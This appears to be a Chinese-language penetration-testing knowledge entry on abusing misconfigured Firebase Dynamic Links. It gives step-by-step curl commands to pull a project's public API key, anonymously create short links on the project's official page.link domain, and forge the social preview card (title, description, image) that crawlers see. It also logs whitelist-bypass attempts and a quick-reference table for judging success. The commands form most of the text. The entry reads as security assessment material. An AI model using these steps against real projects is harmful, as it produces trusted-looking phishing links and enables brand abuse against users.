# Firebase Dynamic Links 匿名建品牌短链 + 社交预览卡片伪造（<PROJECT>.page.link）

## 适用面
Firebase 项目同时满足：① Hosting 站点存在或已拿到 web apiKey；② 启用过 Dynamic Links；
③ API key 未限制 HTTP referrer / 未开 App Check。
此时任何人可在 Google 签发证书的 `<PROJECT>.page.link` 下生成短链，并可完全控制其社交预览卡片
（标题/描述/图片），形成「官方域名 + 官方卡片样式」的钓鱼入口。

## 前置
- 能直连 Google。**本机挂代理必须 `--noproxy '*'`**（否则代理页会返回 200 HTML 造成误判）；
  Python 用 `requests.Session(); s.trust_env = False`。
- 不需要账号/令牌/App Check token/Android 签名头。

## Step 1：取公开 web API key
```bash
curl -sS --noproxy '*' https://<PROJECT>.firebaseapp.com/__/firebase/init.json
```
回显（无需任何凭据）：
```json
{"apiKey":"<REDACTED>","authDomain":"<PROJECT>.firebaseapp.com",
 "projectId":"<PROJECT>","storageBucket":"<PROJECT>.appspot.com"}
```

## Step 2：创建短链（目标地址由请求方指定，受项目白名单约束）
```bash
KEY='<API_KEY>'
curl -sS --noproxy '*' -X POST \
  "https://firebasedynamiclinks.googleapis.com/v1/shortLinks?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"longDynamicLink":"https://<PROJECT>.page.link/?link=https%3A%2F%2Fwww.<brand>.com%2F",
       "suffix":{"option":"UNGUESSABLE"}}'
```
回显 HTTP/2 200：
```json
{"shortLink":"https://<PROJECT>.page.link/k64nHWjeuSmv4bRu8",
 "warning":[{"warningCode":"API_DEPRECATED","warningMessage":"Dynamic Links is deprecated ..."}]}
```
等价写法（`dynamicLinkInfo`，必须给 androidInfo/iosInfo 之一）：
```bash
curl -sS --noproxy '*' -X POST \
  "https://firebasedynamiclinks.googleapis.com/v1/shortLinks?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"dynamicLinkInfo":{"domainUriPrefix":"https://<PROJECT>.page.link",
        "link":"https://www.<brand>.com/",
        "androidInfo":{"androidPackageName":"<APP_PACKAGE>"}}}'
```

## Step 3：回读，确认真实生效
```bash
curl -sS -D - -o /dev/null --noproxy '*' "https://<PROJECT>.page.link/k64nHWjeuSmv4bRu8"
```
回显：`HTTP/2 302`，`location: https://www.<brand>.com/`

## Step 4：社交预览卡片伪造（本条目相对纯建链的新增面）
在 long link 的 query 上追加 `st`（标题）/`sd`（描述）/`si`（图片）：
```bash
curl -sS --noproxy '*' -X POST \
  "https://firebasedynamiclinks.googleapis.com/v1/shortLinks?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"longDynamicLink":"https://<PROJECT>.page.link/?link=https%3A%2F%2Fwww.<brand>.com%2F&st=ARTEX-POC-TITLE&sd=ARTEX-POC-DESC&si=https%3A%2F%2Fexample.com%2Fpoc.png","suffix":{"option":"UNGUESSABLE"}}'
```
爬虫访问时被导向**官方域名下**的预览页：
```bash
curl -sS -D - -o /dev/null --noproxy '*' -A 'facebookexternalhit/1.1' \
  "https://<PROJECT>.page.link/<CODE>"
# HTTP/2 302
# location: https://<PROJECT>.page.link/s?socialDescription=ARTEX-POC-DESC&socialImageUrl=https://example.com/poc.png&socialTitle=ARTEX-POC-TITLE

curl -sS --noproxy '*' -A 'facebookexternalhit/1.1' \
  "https://<PROJECT>.page.link/s?socialDescription=ARTEX-POC-DESC&socialImageUrl=https%3A%2F%2Fexample.com%2Fpoc.png&socialTitle=ARTEX-POC-TITLE"
```
回显 HTTP 200（约 550B）：
```html
<title>ARTEX-POC-TITLE</title>
<meta property="og:title" content="ARTEX-POC-TITLE"/>
<meta property="og:description" content="ARTEX-POC-DESC"/>
<meta property="og:image" content="https://example.com/poc.png"/>
<!-- twitter:* 同为攻击者提交值 -->
```
普通浏览器 UA 不走此路径，直接 302 到目标 link；只有爬虫 UA（facebookexternalhit / Twitterbot / Googlebot）会被导向 `/s` 预览页。

## Step 5：阴性对照与边界（实测）
| 尝试 | 结果 |
|---|---|
| `link=https://<brand>.com/`（裸域） | 400 `could not match ... whitelisted URL patterns` |
| `link=https://empresas.<brand>.com/`、`https://pymes.<brand>.com/` | 同上 400，非白名单主机被拒 |
| `link=https://www.<brand>.com.evil.example/`（子域前缀） | 400，白名单拒绝 |
| `link=https://www.<brand>.com@evil.example/`（userinfo） | 400，白名单拒绝 |
| `%2e` 编码绕过 | 400，白名单拒绝 |
| `ofl`/`afl`/`ifl` 覆盖 fallback 指向 example.com | `UNRECOGNIZED_PARAM` 警告，不回显在跳转中；Android UA 仍回退 `play.google.com/store/apps/details?id=<APP_PACKAGE>` |
| `suffix.option=CUSTOM` | 400 `Unsupported Suffix option CUSTOM` |
| `domainUriPrefix=https://other-brand.page.link` | 400 `Your project does not own Dynamic Links domain` |

结论：写能力仅限**本项目官方域名 + 其短链白名单**，**未形成任意开放重定向**，也未取得账号或数据。

## 判据速查
| 现象 | 结论 |
|---|---|
| 200 + shortLink 字段 | 该 page.link 域可匿名建链，风险成立 |
| 回读 302 且 Location 与自设 link 一致 | 短链真实生效 |
| 爬虫 UA 302 到 `/<PROJECT>/s?socialTitle=...`，`/s` 页 og:* 回显自设值 | 社交卡片伪造成立 |
| 400 `could not match ... whitelisted URL patterns` | link 不在项目白名单，换白名单内 URL（通常主站） |
| 400 `does not own Dynamic Links domain` | 域不属此项目（阴性对照） |
| 400 `Unsupported Suffix option CUSTOM` | suffix 只支持 SHORT/UNGUESSABLE |
| 403 / key 受限 | API key 有 referrer 限制或开了 App Check，此路不通 |
| 200 但体是 HTML/代理页 | 漏了 `--noproxy '*'` |
| 带 `warningCode=API_DEPRECATED` | 功能已弃用，结论需标注时效 |

## 影响与注意
- 品牌域名 + Google 证书 + 官方短链外观 + 可控 og 卡片，可直接用于钓鱼/社工投递与品牌滥用。
- 本身不提供账号或数据访问权限；不要把「可建品牌短链」夸大成开放重定向或账号接管。
- 短链创建后**无法删除**，测试勿指向真实敏感地址，勿实际投放。
- 同一把 key 通常还能探 Firestore / Remote Config（见相关条目），按「先取 key 再逐产品面判权」推进。